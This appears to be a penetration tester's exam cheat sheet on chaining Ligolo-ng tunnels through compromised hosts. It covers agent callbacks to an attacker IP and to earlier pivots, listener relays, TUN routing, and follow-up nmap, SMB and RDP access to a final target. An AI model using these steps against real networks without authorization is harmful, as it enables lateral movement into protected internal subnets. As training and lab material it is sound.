# Ligolo-ng — Double-Pivot / Multi-Hop Operator Notes

![Ligolo-ng Multi-Hop](https://raw.githubusercontent.com/Sanka1pp/HackNotes/main/Assets/ChatGPT%20Image%20Aug%2027%2C%202026%2C%2012_38_11%20AM.png)

## Scenario

You have obtained an initial foothold on a semi-exposed DMZ host (`PH1`).

`PH1` is multi-homed and can communicate with an internal subnet that is not directly reachable from your Attack Box.

A second compromised host (`PH2`) exists on that internal subnet. `PH2` is also multi-homed and provides access to a deeper, firewalled subnet containing the final target.

The Attack Box cannot directly reach either internal subnet.

### Objective

Build a chained Layer-3 tunnel path:

```text
Attack Box → PH1 → PH2 → Target Network
```

The critical challenge is that PH2 cannot connect directly to the Ligolo-ng proxy.

Instead:

```text
PH2 → PH1 listener → Ligolo-ng proxy
```

Each simultaneous Ligolo-ng tunnel uses its own TUN interface:

```text
PH1 → ligolo  → SUBNET 1
PH2 → ligolo2 → SUBNET 2
PH3 → ligolo3 → SUBNET 3
```

The same pattern can be repeated for additional pivots.

### Starting Conditions

You already have:

- A shell on PH1
- Access to PH2 through PH1
- Knowledge of the internal networks reachable from each pivot
- The Ligolo-ng proxy binary
- The appropriate agent binary for each pivot

You do not have:

- Direct Attack Box → SUBNET 1 connectivity
- Direct Attack Box → SUBNET 2 connectivity
- Direct PH2 → Ligolo-ng proxy connectivity

### Objective State

```
BEFORE

ATTACK BOX
    X
    |
    X
    |
   PH1
    |
    |
 SUBNET 1
    |
   PH2
    |
 SUBNET 2
    |
  TARGET


AFTER

                         TUN: ligolo
                    ┌───────────────────┐
                    │                   ▼
ATTACK BOX ─────────┴───────────────► SUBNET 1
    │                                  │
    │                                  PH1
    │                                   │
    │                          listener :11601
    │                                   │
    │                                   ▼
    │                                  PH2
    │                                   │
    │                           TUN: ligolo2
    │                                   │
    └───────────────────────────────────▼
                                   SUBNET 2
                                       │
                                       ▼
                                     TARGET
```

![Ligolo-ng Multi-Hop Pivot Map](https://raw.githubusercontent.com/Sanka1pp/HackNotes/main/Assets/ChatGPT%20Image%20Aug%2027%2C%202026%2C%2012_43_58%20AM.png)

---

````markdown
# LIGOLO-NG MULTI-HOP — EXAM QUICK REFERENCE

> Replace placeholders before execution:
>
> `<ATTACKER_IP>` = Attack Box IP  
> `<PH1_IP>` = PH1 internal/reachable IP  
> `<PH2_IP>` = PH2 internal/reachable IP  
> `<NET1_CIDR>` = Network reachable through PH1  
> `<NET2_CIDR>` = Network reachable through PH2  
> `<TARGET_IP>` = Final target  

---

# CORE RULE — MEMORIZE THIS

```text
PH1 → ATTACK BOX

PH2 → PH1 LISTENER

PH3 → PH2 LISTENER

NEW PIVOT = NEW TUN + NEW ROUTE
````

---

# PHASE 0 — ATTACK BOX: START PROXY

## Terminal 1

```bash
sudo ./proxy -selfcert
```

Leave running.

---

# PHASE 1 — PH1: FIRST PIVOT

## Attack Box — Create TUN 1

```bash
sudo ip tuntap add user $USER mode tun ligolo
sudo ip link set ligolo up
```

## PH1 — Start Agent

Linux:

```bash
chmod +x agent
./agent -connect <ATTACKER_IP>:11601 -ignore-cert
```

Windows:

```powershell
.\agent.exe -connect <ATTACKER_IP>:11601 -ignore-cert
```

---

# PHASE 2 — START PH1 TUNNEL

## Ligolo Console

```text
session
```

Select PH1.

```text
tunnel_start --tun ligolo
```

Check PH1 networks:

```text
ifconfig
```

## Attack Box — Route NET1

```bash
sudo ip route add <NET1_CIDR> dev ligolo
```

## Verify

```bash
ip route
ping -c 2 <PH1_IP>
```

---

# PHASE 3 — CREATE PH1 LISTENER FOR PH2

## Ligolo Console — Select PH1

```text
session
```

Select PH1.

Create listener:

```text
listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp
```

Verify:

```text
listener_list
```

---

# PHASE 4 — PH2: SECOND PIVOT

## Attack Box — Create TUN 2

```bash
sudo ip tuntap add user $USER mode tun ligolo2
sudo ip link set ligolo2 up
```

## PH2 — Start Agent

Linux:

```bash
chmod +x agent
./agent -connect <PH1_IP>:11601 -ignore-cert
```

Windows:

```powershell
.\agent.exe -connect <PH1_IP>:11601 -ignore-cert
```

IMPORTANT:

```text
PH2 CONNECTS TO PH1

NOT TO THE ATTACK BOX
```

---

# PHASE 5 — START PH2 TUNNEL

## Ligolo Console

```text
session
```

Select PH2.

```text
tunnel_start --tun ligolo2
```

Check PH2 networks:

```text
ifconfig
```

## Attack Box — Route NET2

```bash
sudo ip route add <NET2_CIDR> dev ligolo2
```

## Verify

```bash
ip route
ping -c 2 <TARGET_IP>
```

---

# PHASE 6 — THIRD PIVOT (PH3)

## Attack Box — Create TUN 3

```bash
sudo ip tuntap add user $USER mode tun ligolo3
sudo ip link set ligolo3 up
```

## Ligolo Console — Select PH2

```text
session
```

Select PH2.

Create listener:

```text
listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp
```

Verify:

```text
listener_list
```

## PH3 — Start Agent

```bash
./agent -connect <PH2_IP>:11601 -ignore-cert
```

## Ligolo Console — Select PH3

```text
session
```

Select PH3.

```text
tunnel_start --tun ligolo3
```

Check networks:

```text
ifconfig
```

## Attack Box — Route NET3

```bash
sudo ip route add <NET3_CIDR> dev ligolo3
```

## Verify

```bash
ping -c 2 <TARGET_IP>
```

---

# REPEAT PATTERN FOR EVERY ADDITIONAL PIVOT

```text
1. COMPROMISE NEW HOST

2. CREATE NEW TUN

3. CREATE LISTENER ON PREVIOUS PIVOT

4. NEW AGENT CONNECTS TO PREVIOUS PIVOT IP

5. SELECT NEW AGENT SESSION

6. START NEW TUNNEL

7. CHECK NEW HOST NETWORKS

8. ADD ROUTE THROUGH NEW TUN

9. VERIFY
```

---

# FAST COMMAND TEMPLATE — NEW PIVOT

## 1. Create TUN

```bash
sudo ip tuntap add user $USER mode tun <TUN_NAME>
sudo ip link set <TUN_NAME> up
```

## 2. Previous Pivot — Create Listener

```text
listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp
listener_list
```

## 3. New Pivot — Connect Agent

```bash
./agent -connect <PREVIOUS_PIVOT_IP>:11601 -ignore-cert
```

## 4. Ligolo Console

```text
session
```

Select new pivot.

```text
tunnel_start --tun <TUN_NAME>
```

## 5. Identify Network

```text
ifconfig
```

## 6. Attack Box — Route Network

```bash
sudo ip route add <NEW_NETWORK_CIDR> dev <TUN_NAME>
```

## 7. Verify

```bash
ping -c 2 <TARGET_IP>
```

---

# FINAL ACCESS

## Nmap

```bash
nmap -sT -Pn -p- <TARGET_IP>
```

## SMB

```bash
nxc smb <TARGET_IP> -u <USER> -p '<PASSWORD>'
```

## RDP

```bash
xfreerdp /v:<TARGET_IP> /u:<USER> /p:'<PASSWORD>' /cert:ignore
```

---

# RAPID TROUBLESHOOTING

## Agent Will Not Connect

```text
1. Can NEW PIVOT reach PREVIOUS PIVOT IP?

2. Did I create the listener on the PREVIOUS pivot?

3. listener_list

4. Is the agent connecting to:
   PREVIOUS_PIVOT_IP:11601

   NOT ATTACKER_IP?
```

---

## Target Network Unreachable

```text
1. tunnel_list

2. Is the correct TUN interface UP?

3. ip route

4. Does the target network route through
   the correct TUN?

5. Can I reach the previous pivot?

6. Did I calculate the CIDR correctly?
```

---

# EXAM PANIC BOX

```text
PH1
AGENT → ATTACK BOX
TUN    → ligolo
ROUTE  → NET1


PH2
AGENT → PH1
TUN    → ligolo2
ROUTE  → NET2


PH3
AGENT → PH2
TUN    → ligolo3
ROUTE  → NET3
```

# ONE-LINE RULE

```text
FIRST PIVOT → ATTACK BOX
NEXT PIVOT  → PREVIOUS PIVOT
NEW PIVOT   → NEW TUN + NEW ROUTE
```
![Ligolo-ng Multi-Hop Pivot Map](https://raw.githubusercontent.com/Sanka1pp/HackNotes/main/Assets/ChatGPT%20Image%20Aug%2027%2C%202026%2C%2012_43_58%20AM.png)

---
